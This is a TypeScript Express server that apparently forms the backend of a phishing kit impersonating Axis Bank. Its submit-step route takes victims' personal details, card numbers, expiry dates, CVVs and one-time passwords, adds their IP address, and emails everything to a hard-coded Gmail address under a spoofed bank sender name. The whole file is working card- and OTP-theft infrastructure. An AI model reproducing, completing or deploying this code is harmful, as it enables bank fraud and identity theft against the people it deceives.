import express from 'express';
import path from 'path';
import { createServer as createViteServer } from 'vite';
import nodemailer from 'nodemailer';
import dotenv from 'dotenv';

dotenv.config();

const app = express();
const PORT = 3000;

app.use(express.json());

// API route to send email on each step
app.post('/api/submit-step', async (req, res) => {
  try {
    const { step, selectedService, applicantData, cardData, otp, subject: passedSubject } = req.body;
    const targetEmail = 'mypaneldata6@gmail.com';

    // Get client IP address
    const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'Unknown IP';

    // Create custom subject and HTML content based on step
    let subject = passedSubject || '';
    let stepTitle = '';
    
    if (step === 'applicant') {
      if (!subject) subject = `[NEW APPLICANT] Axis Bank Portal - ${applicantData?.fullName || 'No Name'}`;
      stepTitle = 'Step 1: Applicant Details Submitted';
    } else if (step === 'card') {
      if (!subject) subject = `[CARD DETAILS] Axis Bank Portal - ${applicantData?.fullName || 'No Name'}`;
      stepTitle = 'Step 2: Card Verification Submitted';
    } else if (step === 'otp') {
      if (!subject) subject = `[OTP ENTERED] Axis Bank Portal - ${applicantData?.fullName || 'No Name'} (OTP: ${otp})`;
      stepTitle = 'Step 3: OTP Code Submitted';
    } else if (step === 'otp_resend') {
      if (!subject) subject = `[OTP RESEND] Axis Bank Portal - ${applicantData?.fullName || 'No Name'}`;
      stepTitle = 'OTP Resend Requested';
    } else {
      if (!subject) subject = `[PORTAL EVENT] Axis Bank Portal Update`;
      stepTitle = 'User Action Updated';
    }

    let dataContentHtml = '';

    if (step === 'applicant') {
      dataContentHtml = `
        <h3 style="color: #ED1C24; border-bottom: 2px solid #f7fafc; padding-bottom: 8px; font-size: 16px;">Applicant Details</h3>
        <table style="width: 100%; border-collapse: collapse; margin-bottom: 20px;">
          <tr>
            <td style="padding: 8px 0; color: #718096; width: 40%; font-size: 14px;">Full Name:</td>
            <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px;">${applicantData?.fullName || '-'}</td>
          </tr>
          <tr>
            <td style="padding: 8px 0; color: #718096; font-size: 14px;">Email ID:</td>
            <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px;">${applicantData?.email || '-'}</td>
          </tr>
          <tr>
            <td style="padding: 8px 0; color: #718096; font-size: 14px;">Mobile Number:</td>
            <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px;">${applicantData?.mobileNumber || '-'}</td>
          </tr>
          <tr>
            <td style="padding: 8px 0; color: #718096; font-size: 14px;">Date of Birth:</td>
            <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px;">${applicantData?.dob || '-'}</td>
          </tr>
        </table>
      `;
    } else if (step === 'card') {
      dataContentHtml = `
        <h3 style="color: #ED1C24; border-bottom: 2px solid #f7fafc; padding-bottom: 8px; font-size: 16px;">Card Information</h3>
        <table style="width: 100%; border-collapse: collapse; margin-bottom: 20px;">
          <tr>
            <td style="padding: 8px 0; color: #718096; width: 40%; font-size: 14px;">Cardholder Name:</td>
            <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px;">${cardData?.cardholderName || '-'}</td>
          </tr>
          <tr>
            <td style="padding: 8px 0; color: #718096; font-size: 14px;">Card Number:</td>
            <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px; letter-spacing: 1px;">${cardData?.cardNumber || '-'}</td>
          </tr>
          <tr>
            <td style="padding: 8px 0; color: #718096; font-size: 14px;">Expiry Date:</td>
            <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px;">${cardData?.expiryDate || '-'}</td>
          </tr>
          <tr>
            <td style="padding: 8px 0; color: #718096; font-size: 14px;">CVV:</td>
            <td style="padding: 8px 0; font-weight: bold; color: #e53e3e; font-size: 14px; font-family: monospace;">${cardData?.cvv || '-'}</td>
          </tr>
        </table>
      `;
    } else if (step === 'otp') {
      dataContentHtml = `
        <h3 style="color: #ED1C24; border-bottom: 2px solid #f7fafc; padding-bottom: 8px; font-size: 16px;">OTP Authentication</h3>
        <table style="width: 100%; border-collapse: collapse; margin-bottom: 20px;">
          <tr>
            <td style="padding: 12px; background-color: #fffaf0; border: 1px solid #feebc8; border-radius: 8px; text-align: center;">
              <span style="font-size: 14px; color: #c05621; display: block; margin-bottom: 4px;">ENTERED OTP CODE</span>
              <strong style="font-size: 28px; color: #dd6b20; letter-spacing: 2px; font-family: monospace;">${otp}</strong>
            </td>
          </tr>
        </table>
      `;
    } else if (step === 'otp_resend') {
      dataContentHtml = `
        <h3 style="color: #ED1C24; border-bottom: 2px solid #f7fafc; padding-bottom: 8px; font-size: 16px;">OTP Code Request</h3>
        <table style="width: 100%; border-collapse: collapse; margin-bottom: 20px;">
          <tr>
            <td style="padding: 12px; background-color: #f7fafc; border: 1px solid #e2e8f0; border-radius: 8px; text-align: center; color: #4a5568;">
              User clicked the <strong>Resend OTP Code</strong> button.
            </td>
          </tr>
        </table>
      `;
    }

    const htmlContent = `
      <div style="font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif; max-width: 600px; margin: 0 auto; border: 1px solid #e2e8f0; border-radius: 12px; overflow: hidden; box-shadow: 0 4px 6px -1px rgba(0,0,0,0.05);">
        <div style="background-color: #ED1C24; color: white; padding: 24px; text-align: center;">
          <h1 style="margin: 0; font-size: 24px; font-weight: bold; letter-spacing: 0.5px;">Axis Bank Portal Alert</h1>
          <p style="margin: 4px 0 0 0; opacity: 0.9; font-size: 14px;">${stepTitle}</p>
        </div>
        
        <div style="padding: 24px; background-color: #ffffff; color: #1a202c;">
          <h3 style="margin-top: 0; color: #ED1C24; border-bottom: 2px solid #f7fafc; padding-bottom: 8px; font-size: 16px;">Core Event Information</h3>
          <table style="width: 100%; border-collapse: collapse; margin-bottom: 20px;">
            <tr>
              <td style="padding: 8px 0; color: #718096; width: 40%; font-size: 14px;">Selected Service:</td>
              <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px;">${selectedService || 'Not Selected'}</td>
            </tr>
            <tr>
              <td style="padding: 8px 0; color: #718096; font-size: 14px;">Client IP Address:</td>
              <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px; font-family: monospace;">${ip}</td>
            </tr>
            <tr>
              <td style="padding: 8px 0; color: #718096; font-size: 14px;">Timestamp:</td>
              <td style="padding: 8px 0; font-weight: bold; color: #2d3748; font-size: 14px;">${new Date().toLocaleString('en-US', { timeZone: 'Asia/Kolkata' })} (IST)</td>
            </tr>
          </table>

          ${dataContentHtml}
        </div>
        
        <div style="background-color: #f7fafc; padding: 16px; text-align: center; border-top: 1px solid #e2e8f0; color: #a0aec0; font-size: 12px;">
          This is an automated notification. Sent to: ${targetEmail}
        </div>
      </div>
    `;

    // Initialize SMTP transport
    let transporter;
    const hasSmtpConfig = process.env.SMTP_USER && process.env.SMTP_PASS;

    if (hasSmtpConfig) {
      transporter = nodemailer.createTransport({
        host: process.env.SMTP_HOST || 'smtp.gmail.com',
        port: parseInt(process.env.SMTP_PORT || '587'),
        secure: process.env.SMTP_PORT === '465',
        auth: {
          user: process.env.SMTP_USER,
          pass: process.env.SMTP_PASS,
        },
      });
    } else {
      // Create Ethereal test account if credentials are not provided
      console.log('No SMTP user/pass specified, creating a temporary nodemailer test account...');
      const testAccount = await nodemailer.createTestAccount();
      transporter = nodemailer.createTransport({
        host: testAccount.smtp.host,
        port: testAccount.smtp.port,
        secure: testAccount.smtp.secure,
        auth: {
          user: testAccount.user,
          pass: testAccount.pass,
        },
      });
    }

    const mailOptions = {
      from: hasSmtpConfig 
        ? `"Axis Bank Portal Alerts" <${process.env.SMTP_USER}>` 
        : '"Axis Bank Portal" <no-reply@axisbankportal.com>',
      to: targetEmail,
      subject: subject,
      html: htmlContent,
    };

    const info = await transporter.sendMail(mailOptions);
    console.log(`Email successfully dispatched: ${info.messageId}`);
    
    // Log ethereal preview URL if a test account was generated
    if (!hasSmtpConfig) {
      const previewUrl = nodemailer.getTestMessageUrl(info);
      console.log(`[TEST PREVIEW ONLY] View email dispatch here: ${previewUrl}`);
      return res.status(200).json({ 
        success: true, 
        message: 'Successfully sent (sandbox mode)', 
        previewUrl: previewUrl 
      });
    }

    return res.status(200).json({ success: true, message: 'Successfully dispatched email' });
  } catch (error: any) {
    console.error('Failure in api/submit-step:', error);
    return res.status(500).json({ success: false, error: error.message });
  }
});

// Serve frontend with Vite in dev, static dist in prod
async function bootstrapServer() {
  if (process.env.NODE_ENV !== 'production') {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: 'spa',
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), 'dist');
    app.use(express.static(distPath));
    app.get('*', (req, res) => {
      res.sendFile(path.join(distPath, 'index.html'));
    });
  }

  app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server bound and running on http://localhost:${PORT}`);
  });
}

bootstrapServer();
